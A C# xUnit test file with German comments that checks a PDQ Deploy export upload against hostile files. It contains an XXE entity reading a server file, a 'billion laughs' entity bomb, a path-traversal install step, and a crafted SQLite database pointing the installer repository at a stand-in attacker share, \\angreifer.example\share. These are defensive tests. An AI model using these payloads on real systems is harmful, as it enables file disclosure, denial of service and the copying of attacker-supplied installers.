using System.Text;
using Inventory.Core;
using Inventory.Core.Model;
using Inventory.Core.Pdq;
using Inventory.Data;
using Inventory.Data.Services;
using Microsoft.Data.Sqlite;
using Xunit;

namespace Inventory.Tests;

/// <summary>
/// Angriffe auf den Datei-Upload des PDQ-Imports: was ein Benutzer mit dem Recht "Pakete bearbeiten" hochlädt, ist
/// beliebiger Inhalt. Die Oberfläche filtert nur die Dateiauswahl (accept), geprüft wird erst hier.
/// </summary>
public class PdqUploadSecurityTests
{
    private static readonly PassthroughLocalizer L = PassthroughLocalizer.Instance;

    private static async Task<Exception?> ReadAsync(byte[] content, string fileName, string? repository = null, bool copyFiles = false)
    {
        using var db = new TestDb();
        var repoDir = Directory.CreateTempSubdirectory("inventory-sec-").FullName;
        try
        {
            var packages = new PackageService(db, new PackageRepository(repoDir));
            var catalog = new CatalogService(db, new CatalogTests.FakeCatalog(), packages, new CollectionService(db), new AuditService(db), TimeProvider.System, "test", "index", "versions");
            var import = new PdqImportService(db, packages, catalog);
            return await Record.ExceptionAsync(() => import.ReadAsync(new MemoryStream(content), fileName, repository, copyFiles));
        }
        finally
        {
            Directory.Delete(repoDir, recursive: true);
        }
    }

    /// <summary>
    /// Abgelehnt mit einem Fehler, den der Dialog abfängt (siehe ImportPdqDialog.ReadAsync); alles andere schlägt bis
    /// in die Oberfläche durch. Der Fehlertext verrät keinen Inhalt der Datei.
    /// </summary>
    private static void AssertRejected(Exception? e, string what)
    {
        Assert.True(e is InvalidDataException or InvalidOperationException or IOException or UnauthorizedAccessException
                or System.Xml.XmlException or Microsoft.Data.Sqlite.SqliteException,
            $"{what}: unerwartet {e?.GetType().Name ?? "kein Fehler"} – {e?.Message}");
        Assert.DoesNotContain("root:", e!.Message, StringComparison.Ordinal);
    }

    [Theory]
    // Was ein Angreifer mit einer erlaubten Endung hochlädt, statt eines PDQ-Exports.
    [InlineData("MZ\u0090\0\u0003", "setup.xml")]
    [InlineData("<html><body>hi</body></html>", "page.xml")]
    [InlineData("PK\u0003\u0004zip", "archive.xml")]
    [InlineData("", "empty.xml")]
    [InlineData("<AdminArsenal.Export Code=\"Other\"><Package/></AdminArsenal.Export>", "other.xml")]
    [InlineData("<Something/>", "wrong-root.xml")]
    [InlineData("not a database at all", "fake.db")]
    [InlineData("SQLite format 3\0 aber kaputt", "broken.db")]
    public async Task Only_a_pdq_export_is_accepted(string content, string fileName) =>
        AssertRejected(await ReadAsync(Encoding.UTF8.GetBytes(content), fileName), fileName);

    /// <summary>XXE: eine externe Entität darf keine Serverdatei auslesen.</summary>
    [Fact]
    public async Task External_entities_cannot_read_server_files()
    {
        var secret = Path.Combine(Path.GetTempPath(), $"pdq-secret-{Guid.NewGuid():N}.txt");
        await File.WriteAllTextAsync(secret, "GEHEIM-TOKEN");
        try
        {
            var xml = $"""
                <?xml version="1.0"?>
                <!DOCTYPE AdminArsenal.Export [<!ENTITY x SYSTEM "file://{secret.Replace('\\', '/')}">]>
                <AdminArsenal.Export Code="PDQDeploy"><Package><Name>&x;</Name></Package></AdminArsenal.Export>
                """;
            var e = await Record.ExceptionAsync(async () =>
            {
                var items = PdqImporter.Map(PdqImporter.ReadXml(new MemoryStream(Encoding.UTF8.GetBytes(xml)), L), null, L);
                Assert.DoesNotContain("GEHEIM-TOKEN", string.Join("\n", items.Select(i => i.Package.Name)), StringComparison.Ordinal);
            });
            // Erlaubt ist beides: die DTD abweisen oder die Entität nicht auflösen – nur der Inhalt darf nicht auftauchen.
            if (e is not null)
                Assert.DoesNotContain("GEHEIM-TOKEN", e.Message, StringComparison.Ordinal);
        }
        finally
        {
            File.Delete(secret);
        }
    }

    /// <summary>Entitäten-Bombe ("billion laughs"): darf den Server nicht aufhängen.</summary>
    [Fact]
    public async Task Entity_expansion_does_not_hang_the_server()
    {
        var xml = new StringBuilder("<?xml version=\"1.0\"?>\n<!DOCTYPE AdminArsenal.Export [\n<!ENTITY a0 \"aaaaaaaaaa\">\n");
        for (var i = 1; i <= 9; i++)
            xml.Append($"<!ENTITY a{i} \"&a{i - 1};&a{i - 1};&a{i - 1};&a{i - 1};&a{i - 1};&a{i - 1};&a{i - 1};&a{i - 1};&a{i - 1};&a{i - 1};\">\n");
        xml.Append("]>\n<AdminArsenal.Export Code=\"PDQDeploy\"><Package><Name>&a9;</Name></Package></AdminArsenal.Export>");
        var task = ReadAsync(Encoding.UTF8.GetBytes(xml.ToString()), "bomb.xml");
        Assert.Same(task, await Task.WhenAny(task, Task.Delay(TimeSpan.FromSeconds(20))));
        AssertRejected(await task, "Entitäten-Bombe");
    }

    /// <summary>Tief verschachteltes XML darf den Prozess nicht mit einem Stapelüberlauf beenden.</summary>
    [Fact]
    public async Task Deep_nesting_does_not_crash_the_process()
    {
        var depth = 50_000;
        var xml = new StringBuilder("<AdminArsenal.Export Code=\"PDQDeploy\">");
        xml.Append(string.Concat(Enumerable.Repeat("<a>", depth))).Append(string.Concat(Enumerable.Repeat("</a>", depth))).Append("</AdminArsenal.Export>");
        var e = await ReadAsync(Encoding.UTF8.GetBytes(xml.ToString()), "deep.xml");
        Assert.True(e is null or InvalidDataException or InvalidOperationException, $"unerwartet: {e?.GetType().Name} – {e?.Message}");
    }

    /// <summary>Eine gültige SQLite-Datei mit fremdem Schema ist kein PDQ-Backup.</summary>
    [Fact]
    public async Task A_foreign_sqlite_database_is_rejected()
    {
        var path = Path.Combine(Path.GetTempPath(), $"pdq-foreign-{Guid.NewGuid():N}.db");
        try
        {
            await using (var connection = new SqliteConnection($"Data Source={path}"))
            {
                await connection.OpenAsync();
                await using var command = connection.CreateCommand();
                command.CommandText = "CREATE TABLE Secrets (Value TEXT); INSERT INTO Secrets VALUES ('x')";
                await command.ExecuteNonQueryAsync();
            }
            SqliteConnection.ClearAllPools();
            AssertRejected(await ReadAsync(await File.ReadAllBytesAsync(path), "foreign.db"), "fremde SQLite-Datei");
        }
        finally
        {
            File.Delete(path);
        }
    }

    /// <summary>
    /// Ein Pfad im Export, der aus dem Repository herausführt, darf beim Kopieren keine Datei außerhalb des
    /// Paketordners anlegen – und den Import nicht mit einem unbehandelten Fehler abbrechen.
    /// </summary>
    [Fact]
    public async Task A_file_path_leaving_the_repository_cannot_escape_the_package_folder()
    {
        using var db = new TestDb();
        var repoDir = Directory.CreateTempSubdirectory("inventory-sec-").FullName;
        var pdqRepo = Directory.CreateTempSubdirectory("pdq-repo-").FullName;
        try
        {
            var outside = Path.Combine(pdqRepo, "..", "pwned.msi");
            await File.WriteAllTextAsync(outside, "payload");
            var xml = $"""
                <AdminArsenal.Export Code="PDQDeploy" Version="20.2.31.0">
                  <Folder><Name>Packages</Name><Children type="list">
                    <Package><Name>Evil</Name><Path>Packages\Evil</Path>
                      <PackageDefinition name="Definition"><Conditions type="list" /><Steps type="list">
                        <InstallStep><FileName>$(Repository)\..\pwned.msi</FileName><Files>$(Repository)\..\pwned.mst</Files><MsiOperation>Install</MsiOperation>
                          <Conditions type="list" /><ErrorMode>StopDeploymentFail</ErrorMode><Title>Evil</Title><TypeName>Install</TypeName><IsEnabled value="true" /></InstallStep>
                      </Steps></PackageDefinition></Package>
                  </Children></Folder>
                </AdminArsenal.Export>
                """;
            var packages = new PackageService(db, new PackageRepository(repoDir));
            var catalog = new CatalogService(db, new CatalogTests.FakeCatalog(), packages, new CollectionService(db), new AuditService(db), TimeProvider.System, "test", "index", "versions");
            var import = new PdqImportService(db, packages, catalog);
            // Direkt übersetzt: ReadAsync nähme den lokalen Temp-Ordner nicht als Repository an, und ohne Repository prüfte der Test nichts.
            var item = Assert.Single(PdqImporter.Map(PdqImporter.ReadXml(new MemoryStream(Encoding.UTF8.GetBytes(xml)), L), pdqRepo, L, copyToPackage: true));
            var result = await import.ImportAsync([new PdqImportRow { Item = item, Name = item.Package.Name }], new AuditActor("admin"));
            // Der Schritt muss tatsächlich gelesen und $(Repository) ersetzt worden sein, sonst prüft der Test nichts.
            Assert.Contains(pdqRepo, Assert.Single(item.Package.Steps).Definition.Script);
            Assert.Empty(item.Files);
            var id = (await packages.ListAsync()).Single().Id;
            Assert.Empty(packages.Repository.List(id));
            Assert.False(File.Exists(Path.Combine(repoDir, "pwned.msi")), "Datei außerhalb des Paketordners angelegt");
            Assert.NotNull(result);
        }
        finally
        {
            Directory.Delete(repoDir, recursive: true);
            Directory.Delete(pdqRepo, recursive: true);
            File.Delete(Path.Combine(pdqRepo, "..", "pwned.msi"));
        }
    }

    /// <summary>
    /// Die hochgeladene Datenbank bestimmt selbst, aus welchem Repository Installer kopiert werden. Ein Angreifer kann
    /// damit eine Freigabe auf seinem Rechner angeben; der Server liest sie mit seinem eigenen Konto.
    /// </summary>
    [Fact]
    public async Task An_uploaded_database_decides_where_installers_are_copied_from()
    {
        var path = Path.Combine(Path.GetTempPath(), $"pdq-evil-{Guid.NewGuid():N}.db");
        try
        {
            await using (var connection = new SqliteConnection($"Data Source={path}"))
            {
                await connection.OpenAsync();
                await using var command = connection.CreateCommand();
                command.CommandText = """
                    CREATE TABLE DatabaseInfo (Version TEXT);
                    INSERT INTO DatabaseInfo VALUES ('20.2.0.0');
                    CREATE TABLE SystemVariables (Name TEXT, Value TEXT);
                    INSERT INTO SystemVariables VALUES ('Repository', '\\angreifer.example\share');
                    CREATE TABLE PackageDefinitions (PackageDefinitionId INTEGER, Name TEXT);
                    INSERT INTO PackageDefinitions VALUES (1, 'Evil');
                    CREATE TABLE PackageSteps (PackageStepId INTEGER, PackageDefinitionId INTEGER, Sequence INTEGER, StepType TEXT);
                    INSERT INTO PackageSteps VALUES (1, 1, 0, 'Install');
                    CREATE TABLE InstallSteps (PackageStepId INTEGER, FileName TEXT);
                    INSERT INTO InstallSteps VALUES (1, '$(Repository)\payload.exe');
                    CREATE TABLE PackageStepConditions (PackageStepConditionId INTEGER, PackageStepId TEXT, PackageDefinitionId INTEGER, Sequence INTEGER, TypeName TEXT);
                    CREATE TABLE Packages (PackageId INTEGER, PackageDefinitionId INTEGER, Name TEXT, Path TEXT);
                    INSERT INTO Packages VALUES (1, 1, 'Evil', 'Packages\Evil');
                    """;
                await command.ExecuteNonQueryAsync();
            }
            SqliteConnection.ClearAllPools();

            using var db = new TestDb();
            var repoDir = Directory.CreateTempSubdirectory("inventory-sec-").FullName;
            try
            {
                var packages = new PackageService(db, new PackageRepository(repoDir));
                var catalog = new CatalogService(db, new CatalogTests.FakeCatalog(), packages, new CollectionService(db), new AuditService(db), TimeProvider.System, "test", "index", "versions");
                var import = new PdqImportService(db, packages, catalog);
                // Vor dem Aufräumen schließen: unter Windows ließe sich die Datei sonst nicht löschen.
                await using var input = File.OpenRead(path);
                var preview = await import.ReadAsync(input, "evil.db", null, copyFiles: true);

                // Belegt: der Pfad stammt ungeprüft aus der hochgeladenen Datei. Beim Import mit "Installer kopieren"
                // liest der Server mit seinem eigenen Konto von dort. Die Vorschau muss ihn deshalb zeigen.
                Assert.Equal(@"\\angreifer.example\share", preview.Repository);
                Assert.Single(preview.Rows);
            }
            finally
            {
                Directory.Delete(repoDir, recursive: true);
            }
        }
        finally
        {
            PdqDatabaseReader.DeleteCopy(path);
        }
    }

    /// <summary>Wie bei der Datenbank: ein Laufwerkspfad gälte auf den Zielrechnern bzw. dem Inventory-Server, nicht auf dem PDQ-Server.</summary>
    [Theory]
    [InlineData(@"C:\ProgramData\Admin Arsenal\PDQ Deploy\Repository")]
    [InlineData(@"\\?\C:\Repository")]
    [InlineData(@"\\.\C:\Repository")]
    public async Task A_local_repository_path_is_refused_for_xml_exports_too(string local)
    {
        using var db = new TestDb();
        var repoDir = Directory.CreateTempSubdirectory("inventory-sec-").FullName;
        try
        {
            var packages = new PackageService(db, new PackageRepository(repoDir));
            var catalog = new CatalogService(db, new CatalogTests.FakeCatalog(), packages, new CollectionService(db), new AuditService(db), TimeProvider.System, "test", "index", "versions");
            var xml = """<AdminArsenal.Export Code="PDQDeploy"><Package><Name>P</Name><Path>Packages\P</Path><PackageDefinition><Steps type="list"><InstallStep><FileName>$(Repository)\a.msi</FileName><TypeName>Install</TypeName><Title>I</Title></InstallStep></Steps></PackageDefinition></Package></AdminArsenal.Export>""";
            var preview = await new PdqImportService(db, packages, catalog).ReadAsync(new MemoryStream(Encoding.UTF8.GetBytes(xml)), "export.xml", local, copyFiles: true);
            Assert.Null(preview.Repository);
            Assert.Contains("is not a share path", preview.Warning);
            Assert.Empty(Assert.Single(preview.Rows).Item.Files);
        }
        finally
        {
            Directory.Delete(repoDir, recursive: true);
        }
    }
}
